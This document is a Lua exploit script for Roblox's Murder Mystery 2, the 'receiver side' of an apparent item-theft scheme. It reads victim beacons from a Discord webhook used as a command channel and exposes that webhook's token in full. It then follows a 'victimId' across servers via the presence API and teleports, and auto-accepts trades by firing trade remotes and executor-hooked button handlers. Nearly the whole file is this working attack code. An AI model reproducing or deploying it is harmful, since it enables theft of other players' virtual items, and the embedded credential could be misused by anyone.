--=============================================================
--  MM2 CHASE + ACCEPT  |  receiver side (Viivik13)
--=============================================================

if not game:IsLoaded() then
	game.Loaded:Wait()
end

local Players = game:GetService("Players")
local RS = game:GetService("ReplicatedStorage")
local TS = game:GetService("TeleportService")
local VU = game:GetService("VirtualUser")
local HS = game:GetService("HttpService")

local LP = Players.LocalPlayer
local MM2 = 142823291
local WH = "https://discord.com/api/webhooks/1578379641180389497/W8NdR1mg9o26mBSXj_QIe27rSOJIPa_JCz5Y9eUo2PvDNWwk4UJIb6tCvP_p6TjfZBUG"

local RATIO = 3
local RUSH_STABLE = 0.5
local STABLE = 1.2
local HOP_GRACE = 45

local httpReq = request or http_request or (syn and syn.request) or (http and http.request)

local TOKEN = {}
getgenv().chaseToken = TOKEN
local function alive()
	return getgenv().chaseToken == TOKEN
end

if game.PlaceId ~= MM2 then
	local ok = pcall(function()
		TS:Teleport(MM2)
	end)
	if not ok then
		print("[chase] teleport to MM2 failed")
	end
	return
end

--========== presence ==========

local function presence(uid)
	local body = '{"userIds":[' .. tostring(uid) .. "]}"
	local raw = nil

	local ok, res = pcall(function()
		return game:HttpPost("https://presence.roblox.com/v1/presence/users", body, "application/json")
	end)
	if ok and type(res) == "string" and res ~= "" then
		raw = res
	elseif httpReq then
		pcall(function()
			local r = httpReq({
				Url = "https://presence.roblox.com/v1/presence/users",
				Method = "POST",
				Headers = { ["Content-Type"] = "application/json" },
				Body = body,
			})
			if r and r.Body then
				raw = r.Body
			end
		end)
	end

	if not raw then
		return nil
	end

	local dok, data = pcall(function()
		return HS:JSONDecode(raw)
	end)
	if not dok or type(data) ~= "table" then
		return nil
	end

	local list = data.userPresences
	if type(list) ~= "table" or type(list[1]) ~= "table" then
		return nil
	end

	local p = list[1]
	if tonumber(p.userPresenceType) ~= 2 then
		return nil
	end
	if tonumber(p.rootPlaceId) ~= MM2 and tonumber(p.placeId) ~= MM2 then
		return nil
	end
	if type(p.gameId) ~= "string" or p.gameId == "" then
		return nil
	end
	return p.gameId, tonumber(p.placeId)
end

--========== beacons ==========

local function beacons()
	if not httpReq then
		return nil
	end
	local ok, res = pcall(function()
		return httpReq({ Url = WH .. "/messages?limit=10", Method = "GET" })
	end)
	if not ok or not res or not res.Body then
		return nil
	end
	local dok, list = pcall(function()
		return HS:JSONDecode(res.Body)
	end)
	if not dok or type(list) ~= "table" then
		return nil
	end
	local out = {}
	for _, m in ipairs(list) do
		local c = m.content
		if type(c) == "string" then
			local kind, job, ts, uid, val = string.match(c, "^(%a+):([%w%-]+)|(%d+)|(%d+)|(%d+)$")
			if kind and job and ts then
				out[#out + 1] = {
					kind = kind,
					job = job,
					ts = tonumber(ts),
					uid = tonumber(uid),
					value = tonumber(val) or 0,
				}
			end
		end
	end
	return out
end

--========== remotes ==========

local okTrade, TRADE = pcall(function()
	return RS:WaitForChild("Trade", 30)
end)
if not okTrade or not TRADE then
	print("[chase] Trade folder missing")
	return
end

local function grab(name)
	local r = TRADE:FindFirstChild(name)
	if not r then
		r = TRADE:WaitForChild(name, 10)
	end
	return r
end

local AcceptRequest = grab("AcceptRequest")
local AcceptTrade = grab("AcceptTrade")
local GetTradeStatus = TRADE:FindFirstChild("GetTradeStatus")
local UpdateTrade = TRADE:FindFirstChild("UpdateTrade")

if not AcceptRequest or not AcceptTrade then
	print("[chase] trade remotes missing")
	return
end

local lastOffer = nil
if UpdateTrade then
	pcall(function()
		UpdateTrade.OnClientEvent:Connect(function(data)
			if type(data) == "table" and type(data.LastOffer) == "number" then
				lastOffer = data.LastOffer
			end
		end)
	end)
end

--========== anti-afk ==========

LP.Idled:Connect(function()
	pcall(function()
		VU:CaptureController()
		VU:ClickButton2(Vector2.new())
	end)
end)

task.spawn(function()
	while alive() do
		task.wait(45)
		pcall(function()
			VU:CaptureController()
			VU:ClickButton2(Vector2.new())
		end)
	end
end)

--========== gui ==========

local function pg()
	return LP:FindFirstChild("PlayerGui")
end

local function acceptPath(root)
	local c = root:FindFirstChild("Container")
	local t = c and c:FindFirstChild("Trade")
	local a = t and t:FindFirstChild("Actions")
	return a and a:FindFirstChild("Accept")
end

local function acceptFrame()
	local gui = pg()
	if not gui then
		return nil
	end
	for _, name in ipairs({ "TradeGUI_Phone", "TradeGUI" }) do
		local g = gui:FindFirstChild(name)
		if g then
			local a = acceptPath(g)
			if a then
				return a
			end
		end
	end
	for _, g in ipairs(gui:GetChildren()) do
		if g:IsA("ScreenGui") then
			local a = acceptPath(g)
			if a then
				return a
			end
		end
	end
	return nil
end

local function offerCount()
	local gui = pg()
	if not gui then
		return 0
	end
	local n = 0
	for _, g in ipairs(gui:GetChildren()) do
		if g:IsA("ScreenGui") and (g.Name == "TradeGUI" or g.Name == "TradeGUI_Phone") then
			for _, d in ipairs(g:GetDescendants()) do
				if d:IsA("ImageButton") then
					n = n + 1
				end
			end
		end
	end
	return n
end

local function fireConnections(signal)
	pcall(function()
		for _, c in ipairs(getconnections(signal)) do
			if c.Function then
				pcall(c.Function)
			end
		end
	end)
end

local function status()
	if not GetTradeStatus then
		return nil
	end
	local ok, res = pcall(function()
		return GetTradeStatus:InvokeServer()
	end)
	if ok then
		return res
	end
	return nil
end

--========== state ==========

local rush = false

--========== accept ==========

task.spawn(function()
	local lastCount = 0
	local stableSince = 0
	local pressed = 0

	while alive() do
		task.wait(0.4)

		local frame = acceptFrame()

		if not frame then
			lastCount = 0
			stableSince = 0
			pressed = 0
			pcall(function()
				AcceptRequest:FireServer()
			end)
		else
			local count = offerCount()
			local st = status()
			local window = rush and RUSH_STABLE or STABLE

			if count > 0 and count == lastCount then
				if stableSince == 0 then
					stableSince = os.clock()
				elseif os.clock() - stableSince > window then
					pressed = pressed + 1
					local btn = frame:FindFirstChild("ActionButton")
					local confirm = frame:FindFirstChild("Confirm")
					local cbtn = confirm and confirm:FindFirstChild("ActionButton")
					if btn then
						fireConnections(btn.MouseButton1Click)
					end
					task.wait(0.3)
					if cbtn then
						fireConnections(cbtn.MouseButton1Click)
					end
					pcall(function()
						AcceptTrade:FireServer(MM2 * 3, lastOffer or os.time())
					end)
					stableSince = os.clock()
					if pressed % 5 == 0 then
						print("[chase] accept " .. tostring(pressed) .. (rush and " rush" or ""))
					end
				end
			else
				lastCount = count
				stableSince = 0
			end

			if st and st ~= "StartTrade" then
				task.wait(0.4)
			end
		end
	end
end)

--========== chase ==========

local lastTs = 0
local victimId = nil
local lastPresence = 0
local lastDone = 0
local busy = false
local fails = 0
local currentValue = 0
local pendingJob = nil
local hopDue = 0

local function move(job, place)
	if not job or job == game.JobId then
		return
	end
	busy = true
	print("[chase] moving to " .. tostring(job))
	local ok = pcall(function()
		TS:TeleportToPlaceInstance(place or MM2, job, LP)
	end)
	if ok then
		fails = 0
		task.wait(6)
	else
		fails = fails + 1
		print("[chase] teleport failed " .. tostring(fails))
		task.wait(math.min(30, 4 * fails))
	end
	busy = false
end

local function hop()
	busy = true
	hopDue = 0
	print("[chase] leaving finished server")
	currentValue = 0
	local ok = pcall(function()
		TS:Teleport(MM2)
	end)
	if ok then
		fails = 0
		task.wait(6)
	else
		fails = fails + 1
		task.wait(math.min(30, 4 * fails))
	end
	busy = false
end

task.spawn(function()
	while alive() do
		task.wait(1)

		if busy then
			continue
		end

		local inWin = acceptFrame() ~= nil
		local list = beacons()

		if list then
			for _, b in ipairs(list) do
				if b.ts > lastTs and os.time() - b.ts <= 300 then
					lastTs = b.ts
					if b.uid then
						victimId = b.uid
					end

					if b.kind == "job" then
						if b.job == game.JobId then
							currentValue = b.value
							hopDue = 0
							pendingJob = nil
						elseif inWin then
							if not pendingJob and currentValue > 0 and b.value >= currentValue * RATIO then
								pendingJob = b.job
								rush = true
								print("[chase] better hit " .. tostring(b.value) .. " vs " .. tostring(currentValue))
							end
						else
							hopDue = 0
							currentValue = b.value
							move(b.job, MM2)
						end
					elseif b.kind == "done" then
						lastDone = os.time()
						if b.job == game.JobId and not pendingJob then
							hopDue = os.time() + HOP_GRACE
							print("[chase] grace " .. tostring(HOP_GRACE) .. "s")
						end
					end
					break
				end
			end
		end

		if busy then
			continue
		end

		if pendingJob and not acceptFrame() then
			local job = pendingJob
			pendingJob = nil
			rush = false
			move(job, MM2)
			continue
		end

		if hopDue > 0 and os.time() >= hopDue and not acceptFrame() then
			hop()
			continue
		end

		if victimId and os.time() - lastPresence >= 6 and os.time() - lastDone >= 45 and not pendingJob then
			lastPresence = os.time()
			local job, place = presence(victimId)
			if job and job ~= game.JobId then
				move(job, place)
			end
		end
	end
end)
